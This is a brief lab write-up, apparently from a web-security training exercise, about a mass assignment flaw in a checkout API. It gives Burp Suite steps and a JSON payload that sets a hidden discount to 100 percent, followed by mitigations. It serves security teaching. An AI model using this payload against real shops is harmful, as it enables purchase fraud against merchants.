# API Mass Assignment in Checkout

## Vulnerability Name

Mass assignment through hidden checkout properties.

## Description

The checkout API accepted JSON properties that were not exposed in the normal client-side checkout request. The `GET /api/checkout` response revealed a `chosen_discount` object, and the API accepted the same object in `POST /api/checkout`, allowing the discount percentage to be changed to 100.

## Exploitation Steps

1. Logged in as `wiener:peter` and captured the checkout traffic in Burp Proxy.
2. Sent `GET /api/checkout` to Burp Repeater and noted the `chosen_discount` object.
3. Replayed `POST /api/checkout` with `chosen_discount.percentage` set to `100`.
4. Submitted the order and confirmed the checkout returned successfully.
5. Verified the lab banner changed to `Solved`.

## Payloads Used

```http
POST /api/checkout
Content-Type: application/json
```

```json
{
  "chosen_discount": { "percentage": 100 },
  "chosen_products": [
    { "product_id": "1", "quantity": 1 }
  ]
}
```

## Mitigation Techniques

- Use an allowlist of client-editable fields for API request binding.
- Keep pricing and discount decisions server-side.
- Reject unexpected JSON properties.
- Validate checkout totals independently before accepting an order.

## Key Learnings

API responses can reveal internal fields that are accidentally writable. Hidden properties must not be mass-assigned from client JSON.
